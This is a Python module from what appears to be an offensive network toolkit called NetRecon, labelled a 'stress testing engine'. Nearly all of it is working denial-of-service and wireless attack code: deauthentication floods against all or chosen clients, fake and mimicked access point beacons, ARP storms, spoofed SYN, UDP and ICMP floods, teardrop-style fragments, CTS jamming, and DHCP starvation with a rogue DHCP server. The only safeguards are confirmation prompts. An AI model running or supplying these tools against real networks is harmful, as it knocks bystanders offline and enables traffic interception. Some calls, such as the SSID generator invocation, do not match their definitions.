"""
NetRecon — Stress Testing Engine
Network load testing: deauth flood, beacon flood, ARP flood.
FOR AUTHORIZED TESTING ONLY.
"""

import time
import random
import string
import socket
import subprocess
import ipaddress
from dataclasses import dataclass, field
from typing import Callable, Optional
from rich.live import Live
from rich.panel import Panel
from rich.table import Table
from netrecon.utils.console import (
    console, print_success, print_error, print_info, print_warning, confirm_action
)

DEFAULT_DURATION = 30
DEFAULT_MAX_RATE = 10000


@dataclass
class StressMetrics:
    attack_type: str
    target: str
    sent: int = 0
    bytes_sent: int = 0
    started_at: float = field(default_factory=time.time)
    last_sent: int = 0
    last_check: float = field(default_factory=time.time)
    pps: float = 0.0
    impact: str = "n/a"

    def update(self, sent: int = 1, bytes_sent: int = 0) -> None:
        self.sent += sent
        self.bytes_sent += bytes_sent
        now = time.time()
        elapsed = now - self.last_check
        if elapsed >= 1.0:
            self.pps = (self.sent - self.last_sent) / elapsed
            self.last_sent = self.sent
            self.last_check = now

    @property
    def elapsed(self) -> float:
        return time.time() - self.started_at

    @property
    def mbps(self) -> float:
        elapsed = max(self.elapsed, 0.001)
        return (self.bytes_sent * 8) / elapsed / 1_000_000


def _rate_delay(rate: int) -> float:
    return 1.0 / max(1, min(rate, DEFAULT_MAX_RATE))


def _confirm_stress(message: str) -> bool:
    return confirm_action(
        f"{message} Only run this in an isolated lab or with explicit authorization."
    )


def _metrics_panel(metrics: StressMetrics) -> Panel:
    table = Table(show_header=False, box=None)
    table.add_column("Metric", style="bright_cyan")
    table.add_column("Value", style="bold white")
    table.add_row("Attack", metrics.attack_type)
    table.add_row("Target", metrics.target)
    table.add_row("Packets Sent", f"{metrics.sent:,}")
    table.add_row("Rate", f"{metrics.pps:.0f} pkt/s")
    table.add_row("Throughput", f"{metrics.mbps:.2f} Mbps")
    table.add_row("Impact", metrics.impact)
    table.add_row("Elapsed", f"{metrics.elapsed:.1f}s")
    return Panel(table, title="[bold bright_red]Stress Metrics[/bold bright_red]", border_style="red")


def live_stress_display(attacker_fn: Callable[[], tuple[int, int]], attack_name: str, target: str, duration: int = DEFAULT_DURATION, impact_fn: Optional[Callable[[StressMetrics], str]] = None) -> StressMetrics:
    metrics = StressMetrics(attack_name, target)
    with Live(_metrics_panel(metrics), refresh_per_second=4, console=console) as live:
        while metrics.elapsed < duration:
            sent, bytes_sent = attacker_fn()
            metrics.update(sent, bytes_sent)
            if impact_fn:
                metrics.impact = impact_fn(metrics)
            live.update(_metrics_panel(metrics))
    return metrics


def deauth_flood(
    interface: str,
    channel: int,
    duration: int = 30,
    bssid: str = "ff:ff:ff:ff:ff:ff",
    target_client: str = "ff:ff:ff:ff:ff:ff",
    reason_code: int = 7,
    rate: int = 100,
    channel_hop: bool = False,
    pmf_warning: bool = True,
) -> int:
    """Broadcast deauth flood on a channel — disconnects all clients from all APs.

    Args:
        interface: Monitor mode interface
        channel: WiFi channel to flood
        duration: Duration in seconds

    Returns:
        Number of frames sent
    """
    from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp

    console.print("\n[danger]  ╔══════════════════════════════════════════╗[/danger]")
    console.print("[danger]  ║  DEAUTH FLOOD — NETWORK STRESS TEST     ║[/danger]")
    console.print("[danger]  ║  This will disrupt ALL devices on CH {:<3} ║[/danger]".format(channel))
    console.print("[danger]  ╚══════════════════════════════════════════╝[/danger]")

    if pmf_warning:
        print_warning("If Protected Management Frames (802.11w/PMF) are enabled, deauth frames may be ignored.")

    if not _confirm_stress(
        f"Send deauth frames on channel {channel} for {duration}s?"
    ):
        print_warning("Cancelled.")
        return 0

    frame = build_deauth_frame(bssid, target_client, reason_code)
    channels = list(range(1, 14)) if channel_hop else [channel]
    delay = _rate_delay(rate)

    sent = 0
    start = time.time()

    print_info(f"Flooding channel {channel} for {duration}s...")
    try:
        while time.time() - start < duration:
            for ch in channels:
                subprocess.run(["iw", "dev", interface, "set", "channel", str(ch)], capture_output=True, text=True, timeout=5)
                sendp(frame, iface=interface, verbose=False)
                sent += 1
                time.sleep(delay)
            elapsed = int(time.time() - start)
            console.print(
                f"[muted]  Sent: {sent} frames | Rate cap: {rate}pps | Elapsed: {elapsed}s / {duration}s[/muted]",
                end="\r"
            )
    except KeyboardInterrupt:
        print_warning("\nStopped by user.")

    console.print()
    print_success(f"Deauth flood complete. Sent {sent} frames in {int(time.time() - start)}s")
    return sent


def build_deauth_frame(bssid: str, target_client: str = "ff:ff:ff:ff:ff:ff", reason_code: int = 7):
    from scapy.all import RadioTap, Dot11, Dot11Deauth
    return (
        RadioTap()
        / Dot11(type=0, subtype=12, addr1=target_client, addr2=bssid, addr3=bssid)
        / Dot11Deauth(reason=max(1, min(int(reason_code), 45)))
    )


def beacon_flood(
    interface: str,
    ssid_list: list[str] | None = None,
    channel: int = 6,
    count: int = 50,
    duration: int = 30,
    ssid_file: str | None = None,
    encryption: str = "wpa2",
    mimic_real: bool = False,
    rate: int = 100,
) -> int:
    """Beacon flood — create fake WiFi networks.

    Args:
        interface: Monitor mode interface
        ssid_list: List of fake SSIDs (auto-generated if None)
        channel: Channel to broadcast on
        count: Number of fake networks
        duration: Duration in seconds

    Returns:
        Number of beacon frames sent
    """
    from scapy.all import sendp

    mimic_pairs: list[tuple[str, str | None]] = []
    if mimic_real:
        mimic_pairs = discover_real_ap_identities(interface, duration=5)
        if mimic_pairs:
            ssid_list = [ssid for ssid, _bssid in mimic_pairs]
            count = min(count, len(ssid_list))
            print_info(f"Mimic mode loaded {len(mimic_pairs)} real AP identity/identities.")
    if ssid_file:
        ssid_list = load_ssids(ssid_file)
    if ssid_list is None:
        ssid_list = [_random_ssid(realistic=True) for _ in range(count)]
    else:
        # Pad to count
        while len(ssid_list) < count:
            ssid_list.append(_random_ssid())

    console.print("\n[danger]  ╔══════════════════════════════════════════╗[/danger]")
    console.print("[danger]  ║  BEACON FLOOD — FAKE NETWORK GENERATOR  ║[/danger]")
    console.print(f"[danger]  ║  Creating {count:>3} fake SSIDs on CH {channel:<3}      ║[/danger]")
    console.print("[danger]  ╚══════════════════════════════════════════╝[/danger]")

    if not _confirm_stress(f"Create {count} fake WiFi networks on channel {channel} for {duration}s?"):
        print_warning("Cancelled.")
        return 0

    # Set channel
    subprocess.run(
        ["iw", "dev", interface, "set", "channel", str(channel)],
        capture_output=True, text=True, timeout=5
    )

    # Build beacon frames
    frames = []
    for idx, ssid in enumerate(ssid_list[:count]):
        mimic_bssid = mimic_pairs[idx][1] if idx < len(mimic_pairs) else None
        frames.append(build_beacon_frame(ssid, channel, encryption=encryption, bssid=mimic_bssid))

    sent = 0
    start = time.time()

    print_info(f"Broadcasting {count} fake SSIDs...")
    try:
        while time.time() - start < duration:
            loop_start = time.time()
            for frame in frames:
                sendp(frame, iface=interface, verbose=False)
                sent += 1
                time.sleep(_rate_delay(rate))
            elapsed = int(time.time() - start)
            pps = len(frames) / max(time.time() - loop_start, 0.001)
            console.print(
                f"[muted]  Sent: {sent} beacons | {pps:.0f}pps | Unique SSIDs: {len(set(ssid_list[:count]))} | Elapsed: {elapsed}s / {duration}s[/muted]",
                end="\r"
            )
    except KeyboardInterrupt:
        print_warning("\nStopped by user.")

    console.print()
    print_success(f"Beacon flood complete. Sent {sent} beacon frames.")
    return sent


def load_ssids(path: str) -> list[str]:
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [line.strip() for line in f if line.strip() and not line.startswith("#")]


def discover_real_ap_identities(interface: str, duration: int = 5) -> list[tuple[str, str | None]]:
    """Best-effort scan used by beacon mimic mode."""
    try:
        from netrecon.core.wifi_manager import scan_networks
        networks = scan_networks(interface, duration)
        pairs = []
        for net in networks:
            ssid = (net.get("essid") or "").strip()
            bssid = net.get("bssid")
            if ssid:
                pairs.append((ssid, bssid))
        return pairs
    except Exception:
        return []


def build_beacon_frame(ssid: str, channel: int = 6, encryption: str = "wpa2", bssid: str | None = None):
    from scapy.all import RadioTap, Dot11, Dot11Beacon, Dot11Elt, RandMAC
    fake_mac = bssid or str(RandMAC())
    enc = encryption.lower()
    cap = "ESS" if enc in ("open", "opn", "none") else "ESS+privacy"
    dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff", addr2=fake_mac, addr3=fake_mac)
    beacon = Dot11Beacon(cap=cap)
    essid = Dot11Elt(ID="SSID", info=ssid.encode(errors="ignore")[:32])
    channel_elt = Dot11Elt(ID="DSset", info=bytes([channel]))
    rates = Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96\x0c\x12\x18\x24")
    frame = RadioTap() / dot11 / beacon / essid / channel_elt / rates
    if enc == "wpa2":
        frame = frame / Dot11Elt(ID="RSNinfo", info=b"\x01\x00\x00\x0f\xac\x04\x01\x00\x00\x0f\xac\x04\x01\x00\x00\x0f\xac\x02\x00\x00")
    return frame


def arp_flood(interface: str, target_ip: str, duration: int = 30, rate: int = 1000) -> int:
    """ARP request flood — overwhelm a target with ARP requests.

    Args:
        interface: Network interface
        target_ip: Target IP address
        duration: Duration in seconds

    Returns:
        Number of ARP packets sent
    """
    from scapy.all import ARP, Ether, sendp, RandMAC

    console.print("\n[danger]  ╔══════════════════════════════════════════╗[/danger]")
    console.print("[danger]  ║  ARP FLOOD — NETWORK STRESS TEST        ║[/danger]")
    console.print(f"[danger]  ║  Target: {target_ip:<32} ║[/danger]")
    console.print("[danger]  ╚══════════════════════════════════════════╝[/danger]")

    if not _confirm_stress(f"ARP flood {target_ip} for {duration}s?"):
        print_warning("Cancelled.")
        return 0

    # Craft ARP request
    ether = Ether(dst="ff:ff:ff:ff:ff:ff")
    arp = ARP(pdst=target_ip, op=1)  # ARP request

    sent = 0
    start = time.time()

    print_info(f"Flooding {target_ip} with ARP requests...")
    try:
        while time.time() - start < duration:
            # Randomize source MAC to avoid filtering
            ether.src = str(RandMAC())
            arp.hwsrc = ether.src
            arp.psrc = f"192.168.{random.randint(0,255)}.{random.randint(1,254)}"

            sendp(ether / arp, iface=interface, verbose=False)
            sent += 1
            time.sleep(_rate_delay(rate))
            elapsed = int(time.time() - start)
            console.print(
                f"[muted]  Sent: {sent} packets | Elapsed: {elapsed}s / {duration}s[/muted]",
                end="\r"
            )
    except KeyboardInterrupt:
        print_warning("\nStopped by user.")

    console.print()
    print_success(f"ARP flood complete. Sent {sent} packets.")
    return sent


def build_arp_storm_packets(subnet: str, count: int = 256, cam_overflow: bool = True) -> list:
    from scapy.all import ARP, Ether, RandMAC
    net = ipaddress.ip_network(subnet, strict=False)
    packets = []
    for ip in list(net.hosts())[:count]:
        src_mac = str(RandMAC()) if cam_overflow else "ff:ff:ff:ff:ff:ff"
        packets.append(Ether(src=src_mac, dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, pdst=str(ip), hwsrc=src_mac))
    return packets


def arp_storm(interface: str, subnet: str, duration: int = 30, rate: int = 1000, cam_overflow: bool = True) -> int:
    from scapy.all import sendp
    if not _confirm_stress(f"Broadcast ARP storm across {subnet} for {duration}s?"):
        print_warning("Cancelled.")
        return 0
    packets = build_arp_storm_packets(subnet, cam_overflow=cam_overflow)
    sent = 0
    idx = 0
    start = time.time()
    while time.time() - start < duration and packets:
        sendp(packets[idx % len(packets)], iface=interface, verbose=False)
        sent += 1
        idx += 1
        time.sleep(_rate_delay(rate))
    print_success(f"ARP storm complete. Sent {sent} packet(s).")
    return sent


def build_syn_packet(target_ip: str, target_port: int):
    from scapy.all import IP, TCP, RandIP, RandShort
    return IP(dst=target_ip, src=RandIP()) / TCP(sport=RandShort(), dport=target_port, flags="S", seq=0)


def syn_flood(target_ip: str, target_port: int, duration: int = 30, rate: int = 1000) -> int:
    if not _confirm_stress(f"TCP SYN flood {target_ip}:{target_port} for {duration}s?"):
        print_warning("Cancelled.")
        return 0
    def attack() -> tuple[int, int]:
        time.sleep(_rate_delay(rate))
        return _send_l3(build_syn_packet(target_ip, target_port), 60)
    metrics = live_stress_display(
        attack,
        "TCP SYN Flood",
        f"{target_ip}:{target_port}",
        duration,
        lambda m: f"~{m.sent:,} half-open attempts",
    )
    return metrics.sent


def _send_l3(pkt, byte_count: int) -> tuple[int, int]:
    from scapy.all import send
    send(pkt, verbose=False)
    return 1, byte_count


def udp_flood(target_ip: str, target_port: int, duration: int = 30, rate: int = 1000, payload_min: int = 64, payload_max: int = 1400) -> int:
    from scapy.all import IP, UDP, Raw, RandShort
    if not _confirm_stress(f"UDP flood {target_ip}:{target_port} for {duration}s?"):
        print_warning("Cancelled.")
        return 0

    def attack() -> tuple[int, int]:
        size = random.randint(payload_min, payload_max)
        pkt = IP(dst=target_ip) / UDP(sport=RandShort(), dport=target_port) / Raw(random.randbytes(size) if hasattr(random, "randbytes") else bytes(random.getrandbits(8) for _ in range(size)))
        time.sleep(_rate_delay(rate))
        return _send_l3(pkt, size + 28)

    return live_stress_display(attack, "UDP Flood", f"{target_ip}:{target_port}", duration).sent


def icmp_flood(target_ip: str, duration: int = 30, rate: int = 500, size: int = 1400) -> int:
    from scapy.all import IP, ICMP, Raw
    if size > 1472:
        print_warning("Payload exceeds common Ethernet no-fragment threshold; fragmentation may occur.")
    if not _confirm_stress(f"ICMP echo flood {target_ip} for {duration}s?"):
        print_warning("Cancelled.")
        return 0

    def attack() -> tuple[int, int]:
        pkt = IP(dst=target_ip) / ICMP() / Raw(b"X" * max(0, size))
        time.sleep(_rate_delay(rate))
        return _send_l3(pkt, size + 28)

    return live_stress_display(attack, "ICMP Flood", target_ip, duration).sent


def fragmentation_attack(target_ip: str, duration: int = 10, rate: int = 100) -> int:
    from scapy.all import IP, UDP, Raw, fragment, send
    if not _confirm_stress(f"Send overlapping/gapped IP fragments to {target_ip} for {duration}s?"):
        print_warning("Cancelled.")
        return 0
    sent = 0
    start = time.time()
    while time.time() - start < duration:
        pkt = IP(dst=target_ip, id=random.randint(1, 65535)) / UDP(dport=random.randint(1024, 65535)) / Raw(b"F" * 2000)
        frags = fragment(pkt, fragsize=512)
        if len(frags) >= 2:
            frags[1].frag = max(0, frags[0].frag)  # overlap legacy teardrop-style
        for frag in frags:
            send(frag, verbose=False)
            sent += 1
        time.sleep(_rate_delay(rate))
    return sent


def wifi_auth_flood(interface: str, bssid: str, duration: int = 30, rate: int = 100) -> int:
    from scapy.all import RadioTap, Dot11, Dot11Auth, RandMAC, sendp
    if not _confirm_stress(f"Authentication flood {bssid} for {duration}s?"):
        print_warning("Cancelled.")
        return 0
    sent = 0
    start = time.time()
    while time.time() - start < duration:
        src = str(RandMAC())
        frame = RadioTap() / Dot11(type=0, subtype=11, addr1=bssid, addr2=src, addr3=bssid) / Dot11Auth(algo=0, seqnum=1, status=0)
        sendp(frame, iface=interface, verbose=False)
        sent += 1
        time.sleep(_rate_delay(rate))
    return sent


def wifi_assoc_flood(interface: str, bssid: str, ssid: str, duration: int = 30, rate: int = 100) -> int:
    from scapy.all import RadioTap, Dot11, Dot11AssoReq, Dot11Elt, RandMAC, sendp
    if not _confirm_stress(f"Association flood {bssid} for {duration}s?"):
        print_warning("Cancelled.")
        return 0
    sent = 0
    start = time.time()
    while time.time() - start < duration:
        src = str(RandMAC())
        frame = RadioTap() / Dot11(type=0, subtype=0, addr1=bssid, addr2=src, addr3=bssid) / Dot11AssoReq() / Dot11Elt(ID="SSID", info=ssid.encode()[:32])
        sendp(frame, iface=interface, verbose=False)
        sent += 1
        time.sleep(_rate_delay(rate))
    return sent


def cts_to_self(interface: str, duration: int = 10, rate: int = 100) -> int:
    from scapy.all import RadioTap, Dot11, Dot11FCS, sendp, RandMAC
    if not _confirm_stress(f"Send CTS-to-self virtual jamming frames for {duration}s?"):
        print_warning("Cancelled.")
        return 0
    sent = 0
    start = time.time()
    while time.time() - start < duration:
        mac = str(RandMAC())
        frame = RadioTap() / Dot11(type=1, subtype=12, addr1=mac)
        sendp(frame, iface=interface, verbose=False)
        sent += 1
        time.sleep(_rate_delay(rate))
    return sent


def replay_management_frame(interface: str, pcap_path: str, duration: int = 30, rate: int = 100) -> int:
    from scapy.all import rdpcap, sendp, Dot11
    frames = [p for p in rdpcap(pcap_path) if p.haslayer(Dot11) and p[Dot11].type == 0]
    if not frames:
        print_warning("No 802.11 management frames found in capture.")
        return 0
    if not _confirm_stress(f"Replay {len(frames)} management frame(s) from {pcap_path}?"):
        print_warning("Cancelled.")
        return 0
    sent = 0
    idx = 0
    start = time.time()
    while time.time() - start < duration:
        sendp(frames[idx % len(frames)], iface=interface, verbose=False)
        sent += 1
        idx += 1
        time.sleep(_rate_delay(rate))
    return sent


def dhcp_starvation(interface: str, count: int = 500, rate: int = 50, rogue_server: bool = False, gateway: str = "192.168.50.1", dns: str | None = None) -> dict:
    from netrecon.modules.dhcp_starver import DHCPStarver, DHCPRogueServer
    sent_updates = {"sent": 0}
    def on_sent(n: int) -> None:
        sent_updates["sent"] = n
        pct = min(100, int((n / 254) * 100))
        console.print(f"[muted]DHCP starvation progress: {n}/{count} sent, ~{pct}% /24 pool pressure[/muted]", end="\r")
    starver = DHCPStarver(interface=interface, count=count, rate=rate, on_sent=on_sent)
    starver.start_starvation()
    starver.wait()
    responding = detect_dhcp_response(interface, timeout=3)
    if not responding:
        print_warning("No DHCP OFFER observed after starvation burst; pool may be exhausted or server unresponsive.")
    result = {
        "sent": starver.packets_sent,
        "estimated_pool_pressure": min(100, int((starver.packets_sent / 254) * 100)),
        "dhcp_server_responding": responding,
        "rogue_started": False,
    }
    if rogue_server:
        server = DHCPRogueServer(interface=interface, gateway=gateway, dns=dns or gateway)
        server.start()
        result["rogue_started"] = True
        result["rogue_gateway"] = gateway
    console.print()
    return result


def detect_dhcp_response(interface: str, timeout: int = 3) -> bool:
    """Send a single DHCPDISCOVER and watch briefly for a DHCPOFFER."""
    try:
        from scapy.all import Ether, IP, UDP, BOOTP, DHCP, RandMAC, sendp, sniff
        fake_mac = str(RandMAC())
        xid = random.randint(1, 0xFFFFFFFF)
        pkt = (
            Ether(src=fake_mac, dst="ff:ff:ff:ff:ff:ff")
            / IP(src="0.0.0.0", dst="255.255.255.255")
            / UDP(sport=68, dport=67)
            / BOOTP(chaddr=bytes.fromhex(fake_mac.replace(":", "")).ljust(16, b"\x00"), xid=xid, flags=0x8000)
            / DHCP(options=[("message-type", "discover"), "end"])
        )
        sendp(pkt, iface=interface, verbose=False)

        def is_offer(resp) -> bool:
            if not resp.haslayer(DHCP) or not resp.haslayer(BOOTP):
                return False
            if resp[BOOTP].xid != xid:
                return False
            return any(isinstance(opt, tuple) and opt[0] == "message-type" and opt[1] in (2, "offer") for opt in resp[DHCP].options)

        offers = sniff(iface=interface, filter="udp and (port 67 or port 68)", timeout=timeout, stop_filter=is_offer, store=True)
        return any(is_offer(resp) for resp in offers)
    except Exception:
        return False


def bandwidth_test(target_ip: str, rate: str = "10Mbps", duration: int = 30, port: int = 9) -> dict:
    bits_per_second = _parse_rate(rate)
    payload_size = 1200
    pps = max(1, int(bits_per_second / 8 / payload_size))
    sent = udp_flood(target_ip, port, duration=duration, rate=pps, payload_min=payload_size, payload_max=payload_size)
    return {"target": target_ip, "rate": rate, "duration": duration, "packets": sent}


def latency_stress(target_ip: str, duration: int = 60, interval: float = 1.0) -> dict:
    latencies = []
    lost = 0
    deadline = time.time() + duration
    while time.time() < deadline:
        start = time.time()
        try:
            result = subprocess.run(["ping", "-c", "1", "-W", "1", target_ip], capture_output=True, text=True, timeout=2)
            if result.returncode == 0:
                latencies.append((time.time() - start) * 1000)
            else:
                lost += 1
        except Exception:
            lost += 1
        time.sleep(interval)
    avg = sum(latencies) / len(latencies) if latencies else 0
    jitter = (max(latencies) - min(latencies)) if len(latencies) > 1 else 0
    total = len(latencies) + lost
    return {"target": target_ip, "avg_ms": avg, "jitter_ms": jitter, "packet_loss_pct": (lost / total * 100) if total else 0}


def concurrent_connection_storm(target_ip: str, port: int, connections: int = 100, duration: int = 30) -> dict:
    sockets = []
    successes = 0
    failures = 0
    if not _confirm_stress(f"Open {connections} concurrent TCP connections to {target_ip}:{port}?"):
        return {"opened": 0, "failed": 0}
    for _ in range(connections):
        try:
            s = socket.create_connection((target_ip, port), timeout=2)
            sockets.append(s)
            successes += 1
        except Exception:
            failures += 1
    time.sleep(duration)
    for s in sockets:
        try:
            s.close()
        except Exception:
            pass
    return {"opened": successes, "failed": failures, "duration": duration}


def _parse_rate(rate: str) -> int:
    raw = rate.strip().lower()
    if raw.endswith("mbps"):
        return int(float(raw[:-4]) * 1_000_000)
    if raw.endswith("kbps"):
        return int(float(raw[:-4]) * 1_000)
    if raw.endswith("bps"):
        return int(float(raw[:-3]))
    return int(float(raw))


def targeted_deauth_stress(
    interface: str,
    ap_bssid: str,
    ap_channel: int,
    client_macs: list[str],
    packet_count: int = 100,
    interval: float = 0.05,
) -> dict:
    """Send N deauth frames to each selected client on a target AP.

    This is the "Network Stress Test" — it bombards specific devices that
    are already connected to a WiFi router with deauthentication frames.
    Think of it like repeatedly knocking on someone's door and asking them
    to leave — the device gets confused, disconnects, and keeps trying to
    reconnect (stress test).

    Args:
        interface:    Monitor mode WiFi card (e.g. wlan0)
        ap_bssid:     The router's MAC address (e.g. AA:BB:CC:DD:EE:FF)
        ap_channel:   The WiFi channel the router is on (1-165)
        client_macs:  List of client device MACs to target
        packet_count: How many deauth frames to send per client
        interval:     Pause between each frame in seconds

    Returns:
        Dict with stats: {client_mac: frames_sent}
    """
    import subprocess
    from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp

    console.print("\n[danger]  ╔════════════════════════════════════════════════╗[/danger]")
    console.print("[danger]  ║  ⚡ NETWORK STRESS TEST — TARGETED DEAUTH     ║[/danger]")
    console.print("[danger]  ║  FOR AUTHORIZED / OWN NETWORK TESTING ONLY   ║[/danger]")
    console.print("[danger]  ╚════════════════════════════════════════════════╝[/danger]")

    console.print(f"\n[info]  Router (AP):  [key]{ap_bssid}[/key]  CH:{ap_channel}[/info]")
    console.print(f"[info]  Targets:      [key]{len(client_macs)} device(s)[/key][/info]")
    console.print(f"[info]  Frames each:  [key]{packet_count}[/key][/info]")
    console.print(f"[info]  Interval:     [key]{interval}s[/key]\n[/info]")

    if not confirm_action(
        f"Send {packet_count} deauth frames to {len(client_macs)} device(s)? "
        "Devices will be temporarily disconnected."
    ):
        print_warning("Stress test cancelled.")
        return {}

    # Lock the interface to the correct channel
    print_info(f"Locking {interface} to channel {ap_channel}...")
    subprocess.run(
        ["iw", "dev", interface, "set", "channel", str(ap_channel)],
        capture_output=True, text=True, timeout=5,
    )

    results: dict[str, int] = {}

    try:
        from netrecon.utils.tui import tui as _tui
        _tui_on = _tui.is_active
    except Exception:
        _tui_on = False
        _tui = None

    for idx, mac in enumerate(client_macs):
        if _tui_on and _tui:
            _tui.log(f"▸ Targeting device: {mac}  ({_mac_vendor_hint(mac)})",
                     style="bold yellow")
            _tui.set_status(f"Deauthing {mac}  [{idx+1}/{len(client_macs)}]", pct=0)
        else:
            console.print(
                f"\n[warning]  ▸ Targeting device: [key]{mac}[/key]"
                f"  ({_mac_vendor_hint(mac)})[/warning]"
            )

        # Deauth frame: AP → Client
        pkt_ap_to_client = (
            RadioTap()
            / Dot11(addr1=mac, addr2=ap_bssid, addr3=ap_bssid)
            / Dot11Deauth(reason=7)
        )
        # Deauth frame: Client → AP (spoof)
        pkt_client_to_ap = (
            RadioTap()
            / Dot11(addr1=ap_bssid, addr2=mac, addr3=ap_bssid)
            / Dot11Deauth(reason=7)
        )

        sent = 0
        try:
            if _tui_on and _tui:
                # TUI path: update status bar per burst, log to panel
                for j in range(packet_count):
                    sendp(pkt_ap_to_client, iface=interface, verbose=False)
                    sendp(pkt_client_to_ap, iface=interface, verbose=False)
                    sent += 2
                    if j % 10 == 0:
                        pct = ((j + 1) / packet_count) * 100
                        _tui.set_status(
                            f"Deauthing {mac}  {j+1}/{packet_count} frames"
                            f"  [{idx+1}/{len(client_macs)}]",
                            pct=pct,
                        )
                    time.sleep(interval)
            else:
                # Non-TUI path: use Rich Progress bar
                from rich.progress import (
                    Progress, SpinnerColumn, BarColumn,
                    TextColumn, TimeElapsedColumn,
                )
                with Progress(
                    SpinnerColumn(),
                    TextColumn("[bold red]{task.description}"),
                    BarColumn(bar_width=30),
                    TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                    TextColumn("• {task.completed}/{task.total} frames"),
                    TimeElapsedColumn(),
                    console=console,
                ) as prog:
                    task = prog.add_task(f"Deauthing {mac}", total=packet_count)
                    for _ in range(packet_count):
                        sendp(pkt_ap_to_client, iface=interface, verbose=False)
                        sendp(pkt_client_to_ap, iface=interface, verbose=False)
                        sent += 2
                        prog.advance(task)
                        time.sleep(interval)

        except KeyboardInterrupt:
            if _tui_on and _tui:
                _tui.log_warn(f"Stopped early — {sent} frames sent to {mac}")
            else:
                print_warning(f"\nStopped early — sent {sent} frames to {mac}")

        results[mac] = sent
        if _tui_on and _tui:
            _tui.log_ok(f"Done {mac} — {sent} frames sent")
        else:
            print_success(f"  Done: {sent} frames sent to {mac}")


    # Summary
    total = sum(results.values())
    if _tui_on and _tui:
        _tui.log_ok(f"Stress test complete — {total} total frames sent")
        _tui.set_status(f"Complete — {total} frames sent to {len(client_macs)} device(s)", pct=100)
    else:
        console.print(f"\n[success]  ✓ Stress test complete — {total} total frames sent[/success]")
    return results



def _mac_vendor_hint(mac: str) -> str:
    """Give a rough guess at device type from MAC OUI prefix.

    This uses a tiny hardcoded map of common manufacturers — just to make
    the output friendlier. It is NOT exhaustive.
    """
    oui = mac.upper().replace(":", "")[:6]
    # Tiny OUI → vendor map (top IoT/mobile vendors)
    vendors = {
        "FCFB": "Apple",    "A4C3": "Apple",    "3C9C": "Apple",
        "7C11": "Samsung",  "8C77": "Samsung",  "F0E7": "Samsung",
        "00E0": "Microsoft","DC53": "Xiaomi",   "0023": "Qualcomm",
        "4047": "Motorola", "00F4": "Intel",    "3C52": "Intel",
        "D8F2": "Realtek",  "B8D7": "Huawei",   "4CE1": "Huawei",
        "606B": "OnePlus",  "9844": "OnePlus",  "18CC": "Amazon",
        "74C6": "Amazon",   "F04F": "Google",   "6480": "Google",
    }
    hint = vendors.get(oui[:4], vendors.get(oui[:6], "Unknown device"))
    return hint


def _random_ssid() -> str:
    """Generate a random but realistic-looking SSID."""
    prefixes = [
        "Free_WiFi", "Airport_WiFi", "Hotel_Guest", "Starbucks_",
        "McDonalds_Free", "Public_Net", "Guest_WiFi", "OpenNet_",
        "CoffeeShop_", "Library_WiFi", "Campus_Net", "5G_Test_",
        "Hacked_", "FBI_Surveillance_Van_", "Not_A_Virus_",
        "TotallyLegit_", "DefinitelyNotFake_", "Free_Bitcoin_",
    ]
    prefix = random.choice(prefixes)
    suffix = "".join(random.choices(string.digits, k=random.randint(2, 4)))
    return f"{prefix}{suffix}"
